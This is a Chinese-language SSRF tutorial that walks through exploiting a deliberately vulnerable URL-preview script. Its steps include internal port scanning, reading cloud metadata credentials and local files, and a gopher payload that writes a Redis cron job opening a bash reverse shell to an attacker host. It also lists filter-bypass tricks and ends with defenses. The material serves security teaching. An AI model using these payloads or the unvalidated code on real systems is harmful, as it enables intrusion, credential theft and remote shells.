SSRF 服务端请求伪造
========================================

本节导学
----------------------------------------
- 学完能做到：在一个只提供“URL 预览”的站点上，借服务器的身份完成四件事——确认它替我们出网、探测内网端口、读云元数据、用 gopher 打内网 Redis。
- 前置知识：HTTP 报文结构（见 basic/web）、私有地址段与常见端口（见 basic/os）、Redis 的几条基础命令。
- 真实工作中的位置：SSRF 常是从外网进内网的第一跳，评审必查。价值不在回显的几个字节，而在服务器背后那张内网。

原理
----------------------------------------
SSRF（Server Side Request Forgery）就是：应用把“地址”当参数收下，再让服务端把地址取回来。取回来的动作发生在服务器所在的网络里，那个位置比攻击者好得多——能连 127.0.0.1，能连 10.0.0.0/8，能连云厂商的元数据地址。

类比：你在写字楼访客区，前台有内线电话。你报一个分机号，前台替你拨通，再把对面的回答转述给你。你能打到哪，取决于前台的电话权限，不取决于你自己。

因果链：
1. 业务需要一个接受地址的功能：图片抓取、URL 预览、Webhook 回调、RSS 订阅、远程导入、PDF 渲染、头像链接。
2. 开发者把这个地址直接交给 HTTP 客户端，没有“解析后再校验”这一步。
3. 客户端不止支持 http/https，还支持 file、gopher、dict、ftp，也不拒绝回环与私有地址。
4. 于是“取一个 URL”退化成“以服务器身份发任意请求”，连不是 HTTP 的 TCP 数据都能塞进去。

常见危险函数：PHP 侧 ``file_get_contents``、``fsockopen``、``curl_exec``、``readfile``；Python 侧 ``requests.get``、``urllib.request.urlopen``；Java 侧 ``HttpURLConnection``、``RestTemplate``。凡是“把用户给的地址取回来”的代码都是候选点。

分类与判断
----------------------------------------
按反馈方式分（最影响打法）：
- 回显型：响应体直接返回目标内容。判据是换 URL 后返回体内容跟着变，且内容是内网页面。
- 半回显型：只回显状态码、长度、错误信息或耗时。判据是这些指标随目标端口变化。
- 盲型：什么都不返回。判据是只能靠自己的服务器收到连接、或靠时间延迟来判定。

按可控协议分：只有 http/https 时仍能打内网 HTTP 服务；支持 file 就等于半个任意文件读取；支持 gopher/dict 就能封装任意 TCP 流量，Redis、MySQL、FastCGI 都能打。

按注入位置分：查询参数与 JSON 字段里的 URL、Webhook 与回调地址、文件导入的远程地址、PDF/截图渲染目标页，以及被后端拿去“回访”的 ``Referer``、``X-Forwarded-Host``。

前置知识速查
----------------------------------------
1. 地址段：``10.0.0.0/8``、``172.16.0.0/12``、``192.168.0.0/16``、``127.0.0.0/8``、``169.254.0.0/16`` 属于链路本地、云元数据就在这里，另外还有 ``100.64.0.0/10``、``::1``。
2. 端口到服务：6379 Redis、2375 Docker API、9200 Elasticsearch、3306 MySQL、11211 Memcached、9000 FastCGI、10250 kubelet。
3. 元数据地址：AWS/Azure/GCP 都是 ``http://169.254.169.254/``，阿里云是 ``http://100.100.100.200/``，腾讯云是 ``http://metadata.tencentyun.com/``，各有必带头。
4. gopher 规则：``gopher://HOST:PORT/_`` 后接“一次请求的全部字节”；行尾用 ``%0d%0a``；它会吞掉第一个字节，故用下划线占位；发送前再编码一层，``%`` 要写成 ``%25``。
5. URL 解析：``http://a@b/`` 中 userinfo 是 a、host 是 b；``#`` 之后是 fragment，不发给服务端。

环境准备
----------------------------------------
做一个本地 URL 预览服务当靶子，故意不做校验，存成 ``preview.php``：

::

    <?php
    $u = $_GET['url'];
    echo file_get_contents($u);
    ?>

再起内网靶子与接收端：

::

    php -S 0.0.0.0:PORT -t .            # 靶场
    docker run -d -p 6379:6379 redis:6  # 模拟内网 Redis
    nc -lvnp PORT                       # 看服务器有没有连我

就绪判据：取 ``http://example.com/`` 能拿到 HTML；取 ``http://127.0.0.1:6379/`` 能拿到 ``-ERR unknown command`` 一类响应，说明它连内网也不拦。

分步实操
----------------------------------------
Step 1：确认出网点
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
让服务器请求属于我们自己的地址，看它发不发请求。

::

    GET /preview.php?url=http://ATTACKER_HOST:PORT/ HTTP/1.1
    Host: TARGET

应看到：``nc`` 侧出现连接，首行 ``GET / HTTP/1.1``，``User-Agent`` 是 ``curl/7.x`` 或 ``python-requests/2.x``。
判读：拿到连接说明出网可控，User-Agent 暴露后端客户端，选绕过字典要用它。没连接就看时间，指向关闭端口若明显超时，仍是盲型。

Step 2：探测内网端口
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
固定主机遍历端口，用响应差异判断开没开。

::

    for p in $(seq 1 1024); do curl -s -o /dev/null \
      -w "$p %{http_code} %{size_download} %{time_total}\n" \
      "http://TARGET/preview.php?url=http://127.0.0.1:$p/"; done

应看到：开着的端口有内容或非 0 长度；关闭的端口返回 ``Connection refused``，耗时毫秒级。
判读：“拒绝且极快”是端口关闭，“超时”是被防火墙丢包。扫到 6379 有 Redis 错误回显，说明协议层直达，可以上 gopher。

Step 3：读云元数据
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
把目标换成元数据地址，取实例绑定的临时凭据。

::

    url=http://169.254.169.254/latest/meta-data/
    url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
    url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME

    # IMDSv2 要先取令牌，且必须用 PUT
    PUT /latest/api/token HTTP/1.1
    Host: 169.254.169.254
    X-aws-ec2-metadata-token-ttl-seconds: 21600

    # Azure 必须带 Metadata: true，GCP 必须带 Metadata-Flavor: Google
    url=http://169.254.169.254/metadata/instance?api-version=2021-02-01
    url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token

应看到：目录列表、实例 ID、可用区，或一段带 ``AccessKeyId``、``SecretAccessKey``、``Token`` 的 JSON。
判读：拿到临时凭据立刻验证身份，别急着写报告。只能控 URL、不能控方法与头的注入点打不了 IMDSv2，只剩回环与内网服务可打。本地没有真实元数据，可用一行假服务练 URL 构造与回显判读：

::

    while true; do printf 'HTTP/1.1 200 OK\r\nContent-Length: 12\r\n\r\nROLE_NAME_OK' | nc -l -p PORT; done

Step 4：用 file 读本机文件
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
绕开所有 IP 与域名过滤，直接读文件系统。

::

    url=file:///etc/passwd
    url=file:///c:/windows/win.ini
    url=file:///proc/self/environ

应看到：文件原文。能读 ``/proc/self/environ`` 时，往往顺带拿到环境变量里的数据库口令与云凭据。
判读：``file_get_contents`` 与 curl 都支持 file，前提是没被 ``allow_url_fopen`` 或 ``CURLOPT_PROTOCOLS`` 关掉。能读说明只做了域名黑名单，对协议没设限。

Step 5：用 gopher 打 Redis
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
把 Redis 命令按 RESP 协议拼成一行交给 gopher，在无认证 Redis 上写定时任务。先本地直连确认语义：

::

    redis-cli -h 127.0.0.1 config set dir /var/spool/cron/
    redis-cli -h 127.0.0.1 config set dbfilename root
    redis-cli -h 127.0.0.1 set x "\n\n*/1 * * * * bash -i >& /dev/tcp/ATTACKER_HOST/ATTACKER_PORT 0>&1\n\n"
    redis-cli -h 127.0.0.1 save

再压成 gopher 一行——每条命令 ``*N`` 起头、参数 ``$len`` 起头、行尾 ``%0d%0a``，整行 URL 编码后放进 ``url=``：

::

    gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A%2A3%0D%0A%243%0D%0Aset%0D%0A%241%0D%0A1%0D%0A%2464%0D%0A%0A%0A%2A%2F1%20%2A%20%2A%20%2A%20%2A%20bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2FATTACKER_HOST%2FATTACKER_PORT%200%3E%261%0A%0A%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%243%0D%0Adir%0D%0A%2416%0D%0A%2Fvar%2Fspool%2Fcron%2F%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%2410%0D%0Adbfilename%0D%0A%244%0D%0Aroot%0D%0A%2A1%0D%0A%244%0D%0Asave%0D%0A%2A1%0D%0A%244%0D%0Aquit%0D%0A

应看到 ``+OK`` 一类返回；盲打则以“文件是否被写进去”为判据。
判读：gopher 报错通常是三件事之一——少编码一层、行尾用了 ``\n`` 而不是 ``%0d%0a``、首字节被吞导致 RESP 解析失败。Redis 6 以上默认开保护模式，实验环境先关掉。

绕过清单
----------------------------------------
IP 写法变形（绕过私有段正则）：

::

    192.168.0.1 -> 0300.0250.0.1     八进制
    192.168.0.1 -> 0xC0.0xA8.0.1     十六进制
    192.168.0.1 -> 3232235521        十进制整数
    192.168.0.1 -> 0xC0A80001        十六进制整数
    127.0.0.1   -> 127.1 / 0x7f.1    合并位、进制混用
    http://0.0.0.0:PORT/             常被正则遗漏，直接打本地

- 域名解析：``127.0.0.1.nip.io``、``127.0.0.1.sslip.io`` 直接解析到内网地址，先用 ``dig`` 确认再上；``localhost`` 也常被漏掉。
- URL 解析歧义：``http://example.com@127.0.0.1/``、``http://127.0.0.1#@example.com/``、``http://127.0.0.1\@example.com/``，判据是看过滤代码取的是哪一段。
- 跳转与非 HTTP 协议：302 不转发 POST 体、307 转发，POST 型 SSRF 要用 307，短地址可把内网 IP 藏起来；先用 ``dict://127.0.0.1:6379/info`` 做低成本验证，再用 ``gopher://`` 打完整攻击链。
- DNS Rebinding：第一次解析给公网 IP 过校验，第二次解析给 127.0.0.1 打目标，TTL 设 0，赌校验与请求之间的时间差。
- IPv6 与重定向：``http://[::1]:PORT/``、``http://[::ffff:127.0.0.1]/``；允许跟随跳转却不逐跳复查 IP 是最常见的实现缺陷。

验证与判读
----------------------------------------
成功的最小证据链：自己的服务器收到请求（出网可控）→ 内网端口响应有差异（可达）→ 拿到只有内网才有的内容（越权）。
失败时先查三件事：协议是否被限定，试 ``file://``、``dict://`` 是否同样失败；有没有“先解析再校验”，换域名、换跳转、换 IP 写法各试一次；出网是否只放行特定端口，换 80/443 与自定义端口比耗时。

常见坑
----------------------------------------
- curl 成功、脚本失败：``url=`` 没做 URL 编码，``&`` 被外层参数吃掉了。
- gopher 拼对了却报错：漏了开头的下划线占位，第一个字节被吞。
- 返回 200 却是登录页：那是内网服务默认页，不代表有权限，要打接口而不是首页。
- 元数据返回 401/403：IMDSv2 或缺少必带头，先确认版本再判断“没有漏洞”。
- 扫端口全超时：目标只允许特定域名，先测出一个已知可达域名再考虑 DNS Rebinding。

练习
----------------------------------------
1. 在本地 preview 服务上扫 127.0.0.1 的三个开放端口，说明用什么特征区分“关闭”与“过滤”。
2. 用 ``file://`` 读出 ``/etc/passwd``，再想想为什么有些实现只挡了 file 却漏了 gopher。
3. 把 Step 5 的 payload 改写成“写 SSH 公钥”的版本，写出每条命令的 RESP 编码。
4. 给目标加一条“只允许 http/https、host 不含 127.0.0.1”的过滤，再绕过它（提示：域名解析 + 302）。
5. 设计一条检测规则：什么样的出网行为组合最像 SSRF 而不是正常业务。

小结
----------------------------------------
原理是“服务端替攻击者发请求”，判据是“响应或耗时随目标变化”，动作是“确认出网 → 探端口 → 读元数据 → gopher 打内网服务”。
防御主线只有一条：解析后校验 IP、协议与端口白名单、禁止跟随跳转、出网统一走代理并审计。

参考链接
----------------------------------------
- `PortSwigger SSRF <https://portswigger.net/web-security/ssrf>`_
- `A New Era of SSRF（Black Hat USA 2017） <https://www.blackhat.com/docs/us-17/thursday/us-17-Tsai-A-New-Era-Of-SSRF-Exploiting-URL-Parser-In-Trending-Programming-Languages.pdf>`_
- `OWASP SSRF Prevention Cheat Sheet <https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html>`_
- `谈一谈如何在 Python 开发中拒绝 SSRF 漏洞 <https://www.leavesongs.com/PYTHON/defend-ssrf-vulnerable-in-python.html>`_
